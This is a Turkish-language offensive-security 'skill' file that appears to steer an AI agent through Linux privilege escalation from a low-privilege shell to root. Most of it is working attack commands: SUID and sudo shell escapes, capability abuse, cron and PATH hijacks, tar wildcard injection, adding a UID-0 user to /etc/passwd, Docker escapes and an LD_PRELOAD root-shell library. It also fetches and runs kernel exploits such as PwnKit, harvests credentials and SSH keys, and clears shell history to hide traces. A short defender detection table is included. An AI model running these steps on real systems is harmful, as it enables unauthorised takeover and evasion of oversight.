---
name: offensive-linux-privesc
description: "Saldırı güvenliği operasyonları için kapsamlı Linux yetki yükseltme (privilege escalation) metodolojisi. Düşük yetkili shell'den root'a kadar tüm saldırı yüzeyini kapsar: GTFOBins üzerinden SUID/SGID ikili dosya istismarı, Linux capabilities istismarı (cap_setuid, cap_dac_override, cap_dac_read_search), NOPASSWD kuralları ve Baron Samedit (CVE-2021-3156) dahil sudo yanlış yapılandırmaları, yazılabilir betikler üzerinden cron job kötüye kullanımı, PATH ele geçirme ve tar/rsync/chown ile joker karakter (wildcard) enjeksiyonu. Yazılabilir /etc/passwd saldırılarını, NFS no_root_squash istismarını, kernel exploit'lerini (DirtyPipe CVE-2022-0847, DirtyCow CVE-2016-5195, PwnKit CVE-2021-4034), Docker grup kapsayıcı kaçışlarını, paylaşılan kütüphane enjeksiyonu için LD_PRELOAD ve LD_LIBRARY_PATH ele geçirmeyi, systemd servis yanlış yapılandırmalarını ve kimlik bilgisi toplanması için hassas dosya enumerasyonunu içerir. …"
---

# Linux Yetki Yükseltme (Privilege Escalation)

Bir Linux hedefinde düşük yetkili bir shell'e sahipsiniz. Amacınız, yanlış yapılandırmaların, savunmasız yazılımların ve kernel zafiyetlerinin sistematik enumerasyonu ve istismarı yoluyla root'a yükselmektir. Bu skill; pasif keşiften giderek daha agresif tekniklere ilerleyen, güvenilirliği ve gizliliği önceliklendiren yapılandırılmış bir metodoloji sunar.

Her operasyon farkındalıkla başlar. Ne sahip olduğunuzu, sistemin neyi gösterdiğini ve savunmacıların neyi görebileceğini bilin. Düşük şiddetli bulguları yüksek etkili yükseltme yollarına bağlayın.

## Hızlı İş Akışı

1. Hızlı kazanımları ortaya çıkarmak için otomatik enumerasyon çalıştırın (LinPEAS, linux-exploit-suggester).
2. Önce sudo izinlerini, SUID/SGID ikili dosyalarını ve capabilities'leri kontrol edin -- bunlar en yüksek olasılıklı vektörlerdir.
3. Ele geçirme fırsatları için cron job'ları, yazılabilir betikler ve PATH sıralamasını numaralandırın.
4. /etc/passwd, /etc/shadow, servis yapılandırmaları ve SSH anahtarlarının dosya izinlerini inceleyin.
5. no_root_squash'li NFS paylaşımlarını ve Docker grup üyeliğini kontrol edin.
6. Kernel sürümünün parmak izini çıkarın ve son çare olarak uygulanabilir kernel exploit'lerini arayın.
7. Yükseltme yolunu doğrulayın, zinciri belgeleyin ve artefaktları temizleyin.

---

## Otomatik Enumerasyon

Elle incelemeden önce, en geniş bulgu setini ortaya çıkarmak için otomatik araçları çalıştırın. Çıktıyı çevrimdışı inceleme ve çapraz referans için bir dosyaya aktarın.

```bash
# LinPEAS -- transfer and execute
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh | tee /dev/shm/linpeas.out

# Minimal execution to reduce noise on monitored systems
./linpeas.sh -s -q 2>/dev/null | tee /dev/shm/linpeas_quiet.out

# Kernel exploit suggestion
./linux-exploit-suggester.sh --uname "$(uname -r)"

# pspy -- monitor processes without root (watches procfs)
./pspy64 -pf -i 1000 | tee /dev/shm/pspy.out
```

LinPEAS çıktısını bölüm bölüm inceleyin. Kırmızı ve sarı vurgulara odaklanın. SUID bulgularını hemen GTFOBins ile çapraz referanslayın.

---

## SUID/SGID İkili Dosya Kötüye Kullanımı

SUID ikili dosyaları dosya sahibinin yetkileriyle çalışır. Root'a ait olduklarında, keyfi komut çalıştırma, dosya okuma veya dosya yazmaya izin veriyorlarsa doğrudan yükseltme vektörleridir.

### Enumerasyon

```bash
# Find all SUID/SGID binaries
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
find / -perm -u=s -type f -exec ls -la {} \; 2>/dev/null
```

### GTFOBins Üzerinden İstismar

```bash
# If find is SUID
find . -exec /bin/sh -p \;

# If vim is SUID
vim -c ':!/bin/sh'

# If python3 is SUID
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# If cp is SUID -- overwrite /etc/passwd
cp /etc/passwd /dev/shm/passwd.bak
echo 'hacker:$(openssl passwd -1 password):0:0::/root:/bin/bash' >> /dev/shm/passwd_modified
cp /dev/shm/passwd_modified /etc/passwd

# If bash is SUID
bash -p

# If nmap (old interactive mode) is SUID
nmap --interactive
!sh
```

### Özel SUID İkili Analizi

```bash
# Check what libraries a SUID binary loads
ldd /usr/local/bin/custom_suid
strace /usr/local/bin/custom_suid 2>&1 | grep -i open

# Check for relative path calls in the binary
strings /usr/local/bin/custom_suid | grep -E '^[a-z]'
ltrace /usr/local/bin/custom_suid 2>&1
```

Bir SUID ikili dosyası, mutlak yol belirtmeden başka bir programı çağırıyorsa, PATH'in başına kötü amaçlı bir dizin ekleyerek onu ele geçirebilirsiniz.

---

## Linux Capabilities İstismarı

Capabilities, root yetkilerini ayrık birimlere böler. cap_setuid'e sahip bir ikili dosya, SUID olmadan UID'sini 0 yapabilir.

```bash
# Find binaries with capabilities set
getcap -r / 2>/dev/null
```

### İstismar

```bash
# cap_setuid on python3
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_setuid on perl
perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'

# cap_dac_override on vim (read/write any file)
vim /etc/shadow

# cap_dac_read_search on tar (read any file)
tar czf /dev/shm/shadow.tar.gz /etc/shadow
tar xzf /dev/shm/shadow.tar.gz -C /dev/shm/

```

Capabilities yöneticiler tarafından sıklıkla gözden kaçırılır. LinPEAS çıktısında görünürler ama ayrı bir enumerasyonu hak ederler.

---

## Sudo Yanlış Yapılandırmaları

Sudo kuralları gerçek operasyonlarda en yaygın yetki yükseltme vektörüdür. Shell kazandığınız anda `sudo -l` komutunu çalıştırın.

```bash
# List sudo permissions for current user
sudo -l
sudo --version
cat /etc/sudoers 2>/dev/null
```

### NOPASSWD İstismarı

```bash
# If sudo allows vi/vim NOPASSWD
sudo vim -c '!bash'

# If sudo allows less NOPASSWD
sudo less /etc/shadow
!/bin/bash

# If sudo allows awk NOPASSWD
sudo awk 'BEGIN {system("/bin/bash")}'

# If sudo allows find NOPASSWD
sudo find /tmp -exec /bin/bash \;

# If sudo allows env NOPASSWD (LD_PRELOAD)
# See LD_PRELOAD section below

# If sudo allows a script you can write to
echo '/bin/bash' > /path/to/writable_script.sh
sudo /path/to/writable_script.sh

# If sudo allows running as another user
sudo -u targetuser /bin/bash
```

### Baron Samedit -- CVE-2021-3156

```bash
# Check if vulnerable (sudo 1.8.2 through 1.8.31p2, 1.9.0 through 1.9.5p1)
sudoedit -s '\' $(python3 -c 'print("A"*1000)')
# If it crashes/segfaults, it is likely vulnerable

# Exploit (multiple public PoCs available)
git clone https://github.com/blasty/CVE-2021-3156.git
cd CVE-2021-3156
make
./sudo-hax-me-a-sandwich <target_number>

# Check target OS for correct offset
cat /etc/os-release
```

sudoedit'teki bu yığın (heap) tabanlı tampon taşması, çok geniş bir Linux dağıtımı yelpazesini etkiler. Herhangi bir sudo izni gerektirmeden doğrudan root erişimi sağlar.

---

## Cron Job Kötüye Kullanımı

Cron job'ları, cron sahibinin yetkileriyle zamanlamaya göre çalışır. Yazılabilir betikler, PATH yanlış yapılandırmaları ve joker karakter genişletmesi yükseltme yolları oluşturur.

### Enumerasyon

```bash
# System crontabs
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/

# User crontabs
crontab -l
ls -la /var/spool/cron/crontabs/ 2>/dev/null

# Use pspy to discover hidden cron jobs
./pspy64 -pf -i 1000

# Check for writable scripts called by cron
for f in $(grep -r '/' /etc/crontab /etc/cron.d/ 2>/dev/null | grep -oP '/\S+'); do
    ls -la "$f" 2>/dev/null
done
```

### Yazılabilir Cron Betiği

```bash
# If a root cron job calls a writable script
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /path/to/writable_cron_script.sh

# Wait for cron execution, then
/tmp/rootbash -p
```

### Cron'da PATH Ele Geçirme

```bash
# If crontab has PATH=/home/user/bin:/usr/local/sbin:...
# And a cron job calls "backup.sh" without full path
echo '#!/bin/bash' > /home/user/bin/backup.sh
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /home/user/bin/backup.sh
chmod +x /home/user/bin/backup.sh
```

### Joker Karakter (Wildcard) Enjeksiyonu

```bash
# If a root cron job runs: tar czf /backup/archive.tar.gz *
# In the target directory, create files that become tar flags
cd /target/directory
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh privesc.sh'
echo '#!/bin/bash' > privesc.sh
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> privesc.sh
chmod +x privesc.sh

# Similar attack with rsync wildcard
echo '' > '-e sh privesc.sh'

# Similar attack with chown (e.g., chown user:user *)
echo '' > '--reference=/path/to/attacker_owned_file'
```

---

## Yazılabilir /etc/passwd

/etc/passwd herkese yazılabilirse (ciddi bir yanlış yapılandırma), doğrudan root'a eşdeğer bir kullanıcı ekleyebilirsiniz.

```bash
# Check permissions
ls -la /etc/passwd

# Generate password hash
openssl passwd -1 -salt hacker password123
# Output: $1$hacker$6luIRwdGpBvXdP.GMwcZp/

# Append a new root user
echo 'hacker:$1$hacker$6luIRwdGpBvXdP.GMwcZp/:0:0::/root:/bin/bash' >> /etc/passwd

# Or replace root's password hash (more detectable)
# Switch to the new user
su hacker
# Password: password123

# Alternative: use mkpasswd if available
mkpasswd -m sha-512 password123
```

---

## NFS no_root_squash İstismarı

Bir NFS export'u `no_root_squash` ile yapılandırıldığında, uzak root kullanıcısı paylaşımla ilişkili işlemlerde root yetkilerini korur. Bu, saldırgan kontrollü bir makineden SUID ikili dosyalar oluşturulmasına olanak tanır.

```bash
# On the target -- enumerate NFS shares
cat /etc/exports
showmount -e localhost

# Look for no_root_squash
grep -i "no_root_squash" /etc/exports

# On your attack machine (as root)
mkdir /tmp/nfs_mount
mount -t nfs target_ip:/shared_directory /tmp/nfs_mount

# Create a SUID shell
cp /bin/bash /tmp/nfs_mount/rootbash
chmod +s /tmp/nfs_mount/rootbash

# On the target
/shared_directory/rootbash -p
```

---

## Kernel Exploit'leri

Kernel exploit'leri yüksek etkilidir ama kararlılık riski taşır. Daha temiz vektörler mevcut olmadığında kullanın. Önce her zaman kernel sürümünü ve dağıtımı kontrol edin.

### Parmak İzi Çıkarma

```bash
uname -a
uname -r
cat /etc/os-release
cat /proc/version
```

### DirtyPipe -- CVE-2022-0847

```bash
# Affects Linux kernel 5.8 through 5.16.10, 5.15.25, 5.10.102
# Overwrites read-only files by splicing into page cache

# Compile the exploit
gcc -o dirtypipe exploit.c
./dirtypipe /etc/passwd 1 "${replacement_line}"

# Or use the SUID variant
gcc -o dirtypipez dirtypipez.c
./dirtypipez
# Spawns a root shell by overwriting a SUID binary temporarily
```

### DirtyCow -- CVE-2016-5195

```bash
# Affects Linux kernel 2.x through 4.x before 4.8.3
# Race condition in copy-on-write mechanism

# The /etc/passwd overwrite variant
gcc -pthread dirty.c -o dirty -lcrypt
./dirty password123
# Overwrites root entry in /etc/passwd

# The SUID binary variant (firefart)
gcc -pthread cowroot.c -o cowroot
./cowroot
```

### PwnKit -- CVE-2021-4034

```bash
# Affects polkit pkexec (virtually all Linux distros with polkit installed)
# Memory corruption via crafted environment variables

# Compile and run
gcc -shared -fPIC -o pwnkit.so pwnkit.c
gcc -o pwnkit exploit.c
./pwnkit

# One-liner PoC (if available)
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit
chmod +x PwnKit
./PwnKit
```

Kernel exploit'leri sistemi çökerteabilir. Üretim hedeflerinde kesin kernel sürümünü doğrulayın, önce laboratuvar ortamında test edin ve bir geri alma planınız olsun. Kararlılık için DirtyPipe SUID varyantını veya PwnKit'i tercih edin.

---

## Docker Grup Kaçışı

`docker` grubuna üyelik etkin root erişimi sağlar. Docker, host dosya sistemini bir kapsayıcıya bağlamaya (mount) izin verir.

```bash
# Confirm group membership
id
groups

# Mount the host root filesystem
docker run -v /:/hostfs -it ubuntu /bin/bash

# Inside the container, access host filesystem
cat /hostfs/etc/shadow
chroot /hostfs /bin/bash

# Create a SUID bash on the host
cp /hostfs/bin/bash /hostfs/tmp/rootbash
chmod +s /hostfs/tmp/rootbash

# Alternative: use docker socket directly
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

LXD/LXC grup üyeliği benzer bir saldırı yüzeyi sağlar. Ayrıcalıklı bir kapsayıcı oluşturun ve host dosya sistemini bağlayın.

---

## LD_PRELOAD ve LD_LIBRARY_PATH Ele Geçirme

Sudo, `env_keep += LD_PRELOAD` veya `env_keep += LD_LIBRARY_PATH` değerini koruduğunda, root olarak keyfi kod çalıştıran bir paylaşılan kütüphane enjekte edebilirsiniz.

### LD_PRELOAD

```c
// preload.c -- compile and load via sudo
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    system("/bin/bash -p");
}
```

```bash
# Compile
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so preload.c

# Execute with sudo (requires env_keep += LD_PRELOAD in sudoers)
sudo LD_PRELOAD=/tmp/preload.so /usr/bin/any_allowed_command
```

### LD_LIBRARY_PATH

```bash
# Find shared libraries used by a sudo-allowed binary
ldd /usr/sbin/apache2

# Create a malicious replacement
# Target a library like libcrypt.so.1
gcc -fPIC -shared -o /tmp/libcrypt.so.1 preload.c

# Execute with sudo
sudo LD_LIBRARY_PATH=/tmp /usr/sbin/apache2
```

SUID ikili dosyalarının yüklediği paylaşılan kütüphaneleri de ele geçirebilirsiniz. Yazılabilir dizinlerden eksik kütüphane yüklemelerini bulmak için `strace` kullanın, ardından kötü amaçlı `.so` dosyanızı oraya yerleştirin.

---

## Servis Yanlış Yaplandırmaları

Root olarak çalışan servislerin referans verdiği, yazılabilir servis dosyaları veya ikili dosyalar yükseltme fırsatları oluşturur.

```bash
# Find writable service files
find /etc/systemd/system/ /lib/systemd/system/ /etc/init.d/ -writable -type f 2>/dev/null

# Overwrite a writable service binary
cp /path/to/service_binary /path/to/service_binary.bak
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\n/path/to/service_binary.bak "$@"' > /path/to/service_binary
chmod +x /path/to/service_binary

# Create a malicious systemd service (if you can write to the service directory)
cat << 'EOF' > /etc/systemd/system/escalate.service
[Unit]
Description=Escalation
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash'
[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload && systemctl start escalate.service
```

---

## Hassas Dosya Enumerasyonu

Dosyalardan kimlik bilgisi toplama, yanal hareket (lateral movement) veya doğrudan yükseltme yolları sağlayabilir.

```bash
# SSH keys
find / -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# History files
cat ~/.bash_history
find / -name ".*history" -exec cat {} \; 2>/dev/null

# Configuration files with credentials
grep -rl "pass\|pwd\|token\|secret\|key" /etc/ /opt/ /var/www/ /home/ 2>/dev/null
cat /var/www/*/wp-config.php /var/www/*/.env 2>/dev/null

# Backup files and shadow
find / -name "*.bak" -o -name "*.old" -o -name "*.backup" 2>/dev/null
cat /etc/shadow 2>/dev/null
ls -la /etc/shadow
```

---

## Tespit / Savunmacı Görünümü

Yukarıdaki her teknik iz bırakır. Tespit yüzeylerini anlamak, hem daha dikkatli çalışmanıza hem de mavi takımların izleme kurmasına yardımcı olur.

| Teknik | Tespit Göstergesi |
|---|---|
| LinPEAS/enumerasyon | sh'ye pipe edilen curl'un süreç çalıştırması, /proc, /etc, /sys altında geniş çaplı dosya erişim patlamaları |
| SUID kötüye kullanımı | Olağandışı ebeveyn süreçlerden SUID ikili çalıştırma, SUID bağlamından shell açılması |
| Capabilities kötüye kullanımı | SUID olmayan süreçlerden beklenmedik setuid(0) çağrıları, CAP_SETUID kullanımı için audit logları |
| Sudo istismarı | Olağandışı komutlar için sudo kullanımı gösteren auth logları, sudoers dosyası değişiklik zaman damgaları |
| CVE-2021-3156 | sudoedit çökme logları, coredump'lar, audit loglarında yığın bozulma imzaları |
| Cron ele geçirme | Değiştirilmiş cron betikleri (bütünlük izleme), tar flag adlarında yeni dosyalar |
| /etc/passwd yazımı | Dosya bütünlük izleme alarmları, yeni UID 0 girdileri, inotify izleyicileri |
| NFS SUID oluşturma | NFS mount'larında beliren yeni SUID dosyalar, sunucuda NFS audit logları |
| Kernel exploit'leri | Kernel oops/panic mesajları, beklenmedik root süreç açılması, çökme dump'ları |
| Docker kaçışı | Docker API çağrıları, host mount'lu kapsayıcı oluşturma, docker.sock erişimi |
| LD_PRELOAD | Ortam değişkeni loglama, audit loglarında beklenmedik paylaşılan kütüphane yüklemeleri |

Önemli log konumları:

```bash
# Defenders should monitor
/var/log/auth.log        # sudo usage, su attempts, authentication events
/var/log/syslog          # system events, cron execution
/var/log/kern.log        # kernel exploits, crashes
/var/log/audit/audit.log # auditd events (execve, capability use, file access)
journalctl -u <service>  # per-service systemd logs
```

---

## Operasyon Kopyakağıdı (Cheatsheet)

```text
PHASE 1 -- ENUMERATE
  sudo -l                                    # First command. Always.
  id && groups                               # Docker/lxd group?
  find / -perm -4000 -type f 2>/dev/null     # SUID binaries
  getcap -r / 2>/dev/null                    # Capabilities
  cat /etc/crontab && ls -la /etc/cron.*     # Cron jobs
  ls -la /etc/passwd /etc/shadow             # File permissions
  cat /etc/exports 2>/dev/null               # NFS shares
  uname -a && cat /etc/os-release            # Kernel version

PHASE 2 -- QUICK WINS
  GTFOBins lookup for SUID/sudo binaries     # https://gtfobins.github.io
  sudo vim -c '!bash'                        # Sudo escape
  python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'  # cap_setuid
  bash -p                                    # SUID bash

PHASE 3 -- ESCALATION
  Writable cron script injection
  PATH hijack in cron or SUID binary
  LD_PRELOAD via sudo env_keep
  Docker mount host filesystem
  /etc/passwd append (if writable)

PHASE 4 -- KERNEL (last resort)
  linux-exploit-suggester.sh
  DirtyPipe  -> kernel 5.8-5.16
  PwnKit     -> polkit pkexec (most distros)
  DirtyCow   -> kernel 2.x-4.x
  Baron Samedit -> sudo 1.8.2-1.9.5p1

CLEANUP
  Remove SUID shells from /tmp
  Restore modified files from backups
  Clear command history: history -c && unset HISTFILE
  Remove uploaded tools from /dev/shm, /tmp
```

---

## Önemli Kaynaklar

- GTFOBins -- yetki yükseltme için Unix ikili dosyaları: https://gtfobins.github.io
- LinPEAS -- Linux Privilege Escalation Awesome Script: https://github.com/peass-ng/PEASS-ng
- linux-exploit-suggester: https://github.com/The-Z-Labs/linux-exploit-suggester
- pspy -- yetkisiz Linux süreç izleme: https://github.com/DominicBreuker/pspy
- HackTricks Linux Privilege Escalation: https://book.hacktricks.xyz/linux-hardening/privilege-escalation
- CVE-2021-3156 (Baron Samedit): https://nvd.nist.gov/vuln/detail/CVE-2021-3156
- CVE-2022-0847 (DirtyPipe): https://dirtypipe.cm4all.com/
- CVE-2016-5195 (DirtyCow): https://dirtycow.ninja/
- CVE-2021-4034 (PwnKit): https://blog.qualys.com/vulnerabilities-threat-research/2022/01/25/pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec-cve-2021-4034
- MITRE ATT&CK T1548 -- Abuse Elevation Control Mechanism: https://attack.mitre.org/techniques/T1548/
